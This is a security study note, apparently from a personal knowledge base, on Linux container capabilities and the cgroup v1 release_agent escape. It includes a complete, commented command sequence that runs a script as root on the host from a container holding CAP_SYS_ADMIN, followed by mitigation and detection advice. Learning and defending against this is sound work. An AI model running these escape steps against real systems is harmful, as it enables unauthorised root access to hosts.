---
title: "Container Capabilities"
created: 2026-03-11
updated: 2026-12-25
type: concept
tags: [concept, containers, devsecops, exploitation, linux]
---

A container with extra capabilities is often one step from the host. This note covers reading them and the classic `CAP_SYS_ADMIN` escape through the cgroup v1 `release_agent`.

## Check What You Have

```bash
capsh --print                              # readable list, if capsh is installed
grep CapEff /proc/self/status              # always there
capsh --decode=00000000a80425fb            # decode on your own machine
```

| `CapEff` | Meaning |
|----------|---------|
| `00000000a80425fb` | Docker default: 14 capabilities, no `CAP_SYS_ADMIN` |
| `000001ffffffffff` | Everything: privileged container (kernel 5.9 and later) |

Capabilities that can lead to an escape:

| Capability | Why it matters |
|------------|----------------|
| `CAP_SYS_ADMIN` | `mount` and much more, see the escape below |
| `CAP_SYS_MODULE` | Load a kernel module on the host |
| `CAP_SYS_PTRACE` | With the host PID namespace, attach to host processes |
| `CAP_DAC_READ_SEARCH` | Read files past permission checks, `open_by_handle_at` |

## cgroup v1 release_agent Escape

When the last process leaves a cgroup that has `notify_on_release` set, the host kernel runs the program named in the hierarchy's `release_agent`, as root and outside the container.

### Preconditions

1. Root inside the container
2. `CAP_SYS_ADMIN`
3. No AppArmor profile that blocks `mount` (Docker's `docker-default` does), and seccomp allowing it
4. **cgroup v1** mounted read-write

cgroup v2 has no `release_agent` file, so this doesn't work on hosts that only run v2. Docker's documentation lists v2 as the default since Fedora 31, Debian 11 and Ubuntu 21.10. Check first:

```bash
stat -fc %T /sys/fs/cgroup        # cgroup2fs = v2, tmpfs = v1
```

Kernels fixed for **CVE-2022-0492** refuse the write unless the writer holds `CAP_SYS_ADMIN` in the initial user namespace. A container that was given `CAP_SYS_ADMIN` directly, or runs `--privileged`, still passes the check.

### Steps

```bash
# Get a v1 hierarchy to write to, with a group of our own in it
mkdir /tmp/v1 && mount -t cgroup -o rdma cgroup /tmp/v1 && mkdir /tmp/v1/job
# Ask the kernel to run release_agent once the child cgroup is empty
echo 1 > /tmp/v1/job/notify_on_release
# Read the overlayfs upperdir: the host path of this container's writable layer
host_path=`sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab`
# Point release_agent at our script, using the host's view of the path
echo "$host_path/release.sh" > /tmp/v1/release_agent
# Create the script. Inside the container it is /release.sh, on the host it is $host_path/release.sh
echo '#!/bin/sh' > /release.sh
# The command runs on the host. Its output lands in the container's own file system as /result
echo "id > $host_path/result" >> /release.sh
chmod a+x /release.sh
# Put a short-lived process in the child cgroup. When it exits, the cgroup is empty and release_agent fires
sh -c "echo \$\$ > /tmp/v1/job/cgroup.procs"
cat /result
```

If the `rdma` controller isn't available, try another v1 controller that the host has mounted, for example `-o memory`.

How `notify_on_release` in the child cgroup reaches the `release_agent` of the root of the mounted hierarchy:

![](../../Attachments/Pasted%20image%2020240427011318.png)

Big thanks to Edu for helping me understand this.

## Detection and Mitigation

- Don't run `--privileged`, and drop every capability the workload doesn't need (see [[Over-Privileged Containers]])
- Keep the default seccomp and AppArmor profiles: without `CAP_SYS_ADMIN` they already refuse `mount`
- Move hosts to cgroup v2 and patch for CVE-2022-0492
- Alert on writes to `release_agent` and on `mount -t cgroup` from inside a container

## Related Notes

- [[Over-Privileged Containers]] — granting only what is needed
- [[Abusing Namespaces]] — escape through a shared PID namespace
- [[Control Groups (cgroups)]] — what cgroups are for
- [[Linux Sandboxing & Access Control]] — seccomp and AppArmor

## References

- [Trail of Bits: Understanding Docker container escapes](https://blog.trailofbits.com/2019/07/19/understanding-docker-container-escapes/) (original PoC by Felix Wilhelm)
- [Ubuntu Security: CVE-2022-0492](https://ubuntu.com/security/CVE-2022-0492)
- [Linux kernel: Control Group v2](https://docs.kernel.org/admin-guide/cgroup-v2.html)
- Based on: TryHackMe, [*Container Vulnerabilities*](https://tryhackme.com/room/containervulnerabilitiesDG)